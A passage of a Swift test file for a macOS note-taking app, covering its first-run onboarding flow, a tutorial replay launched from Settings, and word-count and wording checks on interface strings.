        ok("a grant that has not taken effect keeps waiting", !f.finished && r.model.items.isEmpty)
    }
    // Skip, Esc and the close button on the try step
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        toTry(f); f.skip()
        ok("Skip ends it for good", f.finished && r.defaults.bool(forKey: FirstRun.doneKey) && closes() == 1)
        ok("Skip saves nothing", r.model.items.isEmpty)
        ok("Skip opens no panel", r.model.view == .collapsed, "\(r.model.view)")
        ok("Skip clears the step", r.defaults.string(forKey: FirstRun.stepKey) == nil)
        f.skip(); f.windowClosed()
        ok("it only ends once", closes() == 1, "\(closes())")
    }
    do {
        // A save after Skip must not reopen anything.
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); f.skip(); await save(r, note: "later")
        ok("a save after Skip opens no panel", r.model.view != .panel, "\(r.model.view)")
    }
    // the shortcut cannot be registered: a notice window, and the try step says so too
    do {
        let r = Rig(); defer { r.cleanup() }
        r.keys.refuse = .taken
        let m = AppModel(vault: Vault(root: r.root), clipboard: r.clip, front: r.front, capture: r.cap, hotkeys: r.keys, systemShortcuts: r.sys, corners: r.corners, scheduler: r.sched, defaults: r.defaults)
        m.voiceAccess = r.voice
        m.start()
        ok("setup: the shortcut did not register", m.hotkeyProblem == .taken, "\(String(describing: m.hotkeyProblem))")
        ok("a dead shortcut raises the notice and puts nothing in the island", m.hotkeyNotice == .taken && m.view == .collapsed, "\(String(describing: m.hotkeyNotice)) \(m.view)")
        let f = FirstRunFlow(model: m); toTry(f)
        ok("a dead shortcut leaves the try step up, for the view to say so", f.step == .tryIt && !f.finished && m.hotkeyProblem != nil)
        ok("the view's line for it passes the banned-word list", Words.everyString.contains(Words.hotkeyLost))
        f.skip()
        ok("Skip still works then", f.finished && r.defaults.bool(forKey: FirstRun.doneKey))
    }
    // Notch gestures off: no panel, the card's own Saved is the payoff
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        r.model.setNotchGestures(false)
        toTry(f); await save(r, note: "x")
        ok("gestures off: it still ends", f.finished)
        ok("gestures off: no panel opens", r.model.view != .panel, "\(r.model.view)")
    }
    // the island is busy with something else
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); r.model.hotkeyPressed(); await r.settle()
        r.model.closeCard(.save, copy: true)       // the island now shows the confirmation
        ok("a busy island is left alone", f.finished && r.model.view != .panel, "\(r.model.view)")
    }
    // the hook is released, so a later card does not reach a finished flow
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); f.skip()
        ok("the hook is released", r.model.onCardClosed == nil)
    }
    // the folder is missing (an unplugged drive chosen in Settings)
    do {
        let (r, f, closes) = fresh(); defer { r.cleanup() }
        toTry(f)
        r.model.vault.relocate(to: URL(fileURLWithPath: "/Volumes/annote-no-such-drive-\(UUID().uuidString)/Annote"))
        r.model.hotkeyPressed(); await r.settle()
        ok("a missing folder says so", r.model.view == .error(.folderMissing), "\(r.model.view)")
        ok("a missing folder saves nothing and keeps waiting", r.model.items.isEmpty && r.cap.selects.isEmpty && !f.finished && closes() == 0)
    }
    // the grant is taken away again after the permissions step (the ad hoc signature changes on a rebuild): the press says so
    do {
        let (r, f, _) = fresh(); defer { r.cleanup() }
        toTry(f); r.cap.hasPermission = false
        r.model.hotkeyPressed(); await r.settle()
        ok("a lost grant at the try step still waits", f.step == .tryIt && !f.finished && r.model.view == .error(.screenOff), "\(r.model.view)")
    }

    // the words
    do {
        let strings = [Words.firstRunContinue, Words.firstRunTry, Words.firstRunSkip, Words.firstRunLine, Words.firstRunAllowTitle, Words.firstRunAllow, Words.permScreenWhy, Words.permVoice, Words.permVoiceWhy]
        ok("the labels pass the banned-word list", strings.allSatisfy { Words.everyString.contains($0) })
        ok("the model step's words pass the banned-word list", [Words.firstRunModelTitle, Words.firstRunModelWhy, Words.firstRunModelPrivate].allSatisfy { Words.everyString.contains($0) })
        ok("the model step says what a model is for and that it is optional", Words.firstRunModelWhy.contains("ask questions about your saved notes") && Words.firstRunModelWhy.contains("Optional"))
        ok("the model step says the model runs here, and never claims nothing goes online (a download does)", Words.firstRunModelPrivate.contains("runs on this Mac") && !Words.firstRunModelPrivate.lowercased().contains("online") && !Words.firstRunModelPrivate.lowercased().contains("offline"))
        ok("each step is a counted state", ["first-run window, allow access (assumed 24)", "first-run window, choose a model (assumed 42)", "first-run window, try it", "first-run window, try it, shortcut taken", "shortcut notice window (assumed 32)"]
            .allSatisfy { n in Words.budgets.contains { $0.state == n } })
        ok("the try step says nothing about permissions", !Words.firstRunTry.lowercased().contains("permission") && !Words.firstRunLine.lowercased().contains("permissi"))
        ok("each permission has one short reason", [Words.permScreenWhy, Words.permVoiceWhy].allSatisfy { Words.count($0) <= 8 })
        ok("the voice reason says it stays on this Mac", Words.permVoiceWhy.contains("Stays on this Mac"))
        ok("the note placeholder is Add a note", Words.placeholder == "Add a note")
    }
    // the shortcut notice window's words
    do {
        let causes = [HotkeyProblem.macOS("the next input source"), .macOS("Spotlight"), .taken, .failed(1), .needsModifier].map(Words.noticeCause)
        ok("notice words: every string passes the banned-word list", ([Words.noticeTitle, Words.noticeFix, Words.openKeyboardShortcuts] + causes).allSatisfy { Words.everyString.contains($0) })
        ok("notice words: the macOS cause names what macOS uses it for", Words.noticeCause(.macOS("the next input source")).contains("the next input source"))
        let worst = [Words.noticeTitle, Words.noticeCause(.macOS("the next input source")), Words.noticeFix, Words.openKeyboardShortcuts, "Space", Words.openSettings, Words.close].reduce(0) { $0 + Words.count($1) }
        ok("notice words: inside 32", worst <= 32, "\(worst)")
        ok("notice words: no em dash, middot, exclamation mark or symbol", ([Words.noticeTitle, Words.noticeFix, Words.openKeyboardShortcuts] + causes).allSatisfy { s in !["—", "·", "!", "✓", "●"].contains { s.contains($0) } })
    }

    // ---- View tutorial (owner, 2026-12-17): first run again, from Settings, as a replay ----
    /// A vault that is already in use: three items, first run long done. This is the person who will press the button.
    func inUse() async -> (Rig, FirstRunFlow, () -> Int) {
        let r = Rig()
        r.defaults.set(true, forKey: FirstRun.doneKey)
        for n in 1...3 { r.model.hotkeyPressed(); await r.settle(); r.model.draft = "note \(n)"; r.model.closeCard(.save) }
        var closes = 0
        let f = FirstRunFlow(model: r.model, step: .welcome, replay: true)
        f.closeWindow = { closes += 1 }
        return (r, f, { closes })
    }
    do {
        let (r, f, closes) = await inUse(); defer { r.cleanup() }
        ok("replay: the vault already holds items, as it does for the person who presses the button", r.model.items.count == 3, "\(r.model.items.count)")
        f.begin()
        ok("replay: the welcome's button goes on although items are saved, where first run would have ended", f.step == .allow && !f.finished && closes() == 0, "\(f.step) finished \(f.finished)")
        f.next()
        ok("replay: the permissions step goes on although items are saved", f.step == .model && !f.finished, "\(f.step)")
        f.modelNext()
        ok("replay: the model step goes on although items are saved", f.step == .tryIt && !f.finished, "\(f.step)")
        ok("replay: it reaches all four steps in order and nothing closed the window", closes() == 0)
    }
    do {
        // Every permission already on: first run skips the permissions step, a replay shows it (its rows say On).
        let (r, f, _) = await inUse(); defer { r.cleanup() }
        r.cap.hasPermission = true; r.voice.isGranted = true; f.readGrants()
        f.begin()
        ok("replay: with every permission on the permissions step is still shown", f.step == .allow, "\(f.step)")
        ok("replay: and its rows read as on", f.screenGranted && f.voiceGranted)
        let r2 = Rig(); defer { r2.cleanup() }
        r2.cap.hasPermission = true; r2.voice.isGranted = true
        let first = FirstRunFlow(model: r2.model); first.begin()
        ok("replay: first run itself still skips the permissions step when all is on (the contrast this guards)", first.step == .tryIt, "\(first.step)")
    }
    do {
        // A model already ready: first run skips the step, a replay keeps it.
        let (r, f, _) = await inUse(); defer { r.cleanup() }
        r.model.models.apple = AppleModel(reader: { .ready(contextTokens: 4096) })
        f.begin(); f.next(); await f.modelStepOpened()
        ok("replay: with a model ready the model step is still shown", f.step == .model && f.lookedAtModels && f.modelReady, "\(f.step)")
        let r2 = Rig(); defer { r2.cleanup() }
        r2.model.models.apple = AppleModel(reader: { .ready(contextTokens: 4096) })
        let first = FirstRunFlow(model: r2.model); first.begin(); first.next(); await first.modelStepOpened()
        ok("replay: first run itself still skips a ready model (the contrast this guards)", first.step == .tryIt, "\(first.step)")
    }
    do {
        // The permissions step's timer ends first run when something is saved. A replay must not end because of it.
        let (r, f, _) = await inUse(); defer { r.cleanup() }
        f.begin()
        r.sched.fire(FirstRunFlow.watchKey)
        ok("replay: the permissions timer does not end it although items are saved", f.step == .allow && !f.finished, "\(f.step) finished \(f.finished)")
        f.permissionChanged()
        ok("replay: re-reading the grants does not end it either", f.step == .allow && !f.finished)
    }
    do {
        // Nothing is read from or written to the remembered step or the done flag, so a quit in the middle changes nothing at next launch.
        let r = Rig(); defer { r.cleanup() }
        let f = FirstRunFlow(model: r.model, step: .welcome, replay: true)
        ok("replay: nothing is remembered before it starts", r.defaults.string(forKey: FirstRun.stepKey) == nil && !r.defaults.bool(forKey: FirstRun.doneKey))
        f.begin(); f.next(); f.modelNext()
        ok("replay: it remembers no step on the way through", r.defaults.string(forKey: FirstRun.stepKey) == nil, "\(String(describing: r.defaults.string(forKey: FirstRun.stepKey)))")
        f.skip()
        ok("replay: Skip ends it and the window closes", f.finished)
        ok("replay: ending it does not mark first run done", !r.defaults.bool(forKey: FirstRun.doneKey))
        ok("replay: ending it leaves no step behind", r.defaults.string(forKey: FirstRun.stepKey) == nil)
    }
    do {
        // A person whose vault never showed first run (done unset, a renamed project, many items) must still not see it at the next launch.
        let r = Rig(); defer { r.cleanup() }
        for n in 1...2 { r.model.hotkeyPressed(); await r.settle(); r.model.draft = "n\(n)"; r.model.closeCard(.save) }
        let before = FirstRun.stepAtLaunch(r.model)
        let f = FirstRunFlow(model: r.model, step: .welcome, replay: true)
        f.begin(); f.windowClosed()
        ok("replay: closing the window mid-way ends it", f.finished)
        ok("replay: the next launch decides exactly as it did before", FirstRun.stepAtLaunch(r.model) == before && !r.defaults.bool(forKey: FirstRun.doneKey), "\(String(describing: FirstRun.stepAtLaunch(r.model)))")
    }
    do {
        // A save made on an earlier step is only a save. The first save on the try step is what ends a replay, with the Timeline as payoff.
        let (r, f, closes) = await inUse(); defer { r.cleanup() }
        f.begin()
        let before = r.model.items.count
        r.model.hotkeyPressed(); await r.settle(); r.model.draft = "early"; r.model.closeCard(.save)
        ok("replay: a save on the permissions step is saved", r.model.items.count == before + 1)
        ok("replay: and does not end the walk-through", !f.finished && f.step == .allow && closes() == 0, "\(f.step) finished \(f.finished)")
        f.next()
        r.model.hotkeyPressed(); await r.settle(); r.model.draft = "early again"; r.model.closeCard(.save)
        ok("replay: nor does a save on the model step", !f.finished && f.step == .model && closes() == 0, "\(f.step) finished \(f.finished)")
        f.modelNext()
        ok("replay: on the try step now", f.step == .tryIt, "\(f.step)")
        r.model.hotkeyPressed(); await r.settle(); r.model.draft = "the lesson"; r.model.closeCard(.save)
        ok("replay: the first save on the try step ends it", f.finished && closes() == 1, "\(f.step) finished \(f.finished) closes \(closes())")
        ok("replay: ending it with the first save does not touch the done flag a vault in use already has", r.defaults.bool(forKey: FirstRun.doneKey))
        ok("replay: and the Timeline opens as the payoff", r.model.view == .panel && r.model.tab == .timeline, "\(r.model.view)")
    }
    do {
        // Settings has the button, and it reaches the app.
        let r = Rig(); defer { r.cleanup() }
        let st = SettingsState(model: r.model, recorder: FakeRecorder())
        var pressed = 0
        st.viewTutorial()
        ok("tutorial: with nothing wired, the button does nothing and nothing breaks", pressed == 0)
        r.model.viewTutorial = { pressed += 1 }
        st.viewTutorial()
        ok("tutorial: the About row's button reaches the app", pressed == 1, "\(pressed)")
        ok("tutorial: it asks once for one press", pressed == 1)
    }
    do {
        // The launcher. The real first run listens on `model.onCardClosed`, and a second flow would take that over, so a window that is
        // already up is brought forward and no second flow is made. Quiet mode: the window is transparent and behind everything.
        let r = Rig(); defer { r.cleanup() }
        var closed = 0
        let real = FirstRunWindowController(model: r.model, step: .allow, openSettings: {})
        real.show()
        ok("launcher: the real first run window is up", real.isVisible)
        let got = FirstRunWindowController.tutorial(model: r.model, current: real, openSettings: {}, onClosed: { closed += 1 })
        ok("launcher: with first run up it hands back that window and makes no second flow", got === real)
        r.model.hotkeyPressed(); await r.settle(); r.model.draft = "first"; r.model.closeCard(.save)
        ok("launcher: the real first run ended on that save", real.flow.finished && r.defaults.bool(forKey: FirstRun.doneKey), "finished \(real.flow.finished)")
        ok("launcher: and it is a real first run, not a replay", !real.flow.replay)

        // After it closed, the same call makes a replay that starts at the welcome.
        let again = FirstRunWindowController.tutorial(model: r.model, current: real, openSettings: {}, onClosed: { closed += 1 })
        ok("launcher: once the window is closed it makes a new one", again !== real)
        ok("launcher: that one is a replay, at the welcome, and is shown", again.flow.replay && again.flow.step == .welcome && again.isVisible)
        // Pressed again while the replay is up: the same window, not a third.
        let twice = FirstRunWindowController.tutorial(model: r.model, current: again, openSettings: {}, onClosed: { closed += 1 })
        ok("launcher: pressed twice it gives the same window", twice === again)
        again.flow.skip()
        ok("launcher: Skip closes it and tells the app", !again.isVisible && closed == 1, "closed \(closed) visible \(again.isVisible)")
        ok("launcher: and a replay did not unset done", r.defaults.bool(forKey: FirstRun.doneKey))
    }
    do {
        // The words: a label and one button, held to the lists.
        let strings = [Words.aboutTutorial, Words.aboutViewTutorial]
        ok("tutorial words: held to the banned-word list", strings.allSatisfy { Words.everyString.contains($0) })
        ok("tutorial words: the label is one word and the button is two", Words.count(Words.aboutTutorial) == 1 && Words.count(Words.aboutViewTutorial) == 2)
        ok("tutorial words: they are in every About budget, because the row is always drawn", Words.budgets.filter { $0.state.hasPrefix("settings, About") }.allSatisfy { b in strings.allSatisfy { b.strings.contains($0) } })
        ok("tutorial words: there are four About budgets and they share one limit", Set(Words.budgets.filter { $0.state.hasPrefix("settings, About") }.map(\.max)).count == 1 && Words.budgets.filter { $0.state.hasPrefix("settings, About") }.count == 4)
    }
}
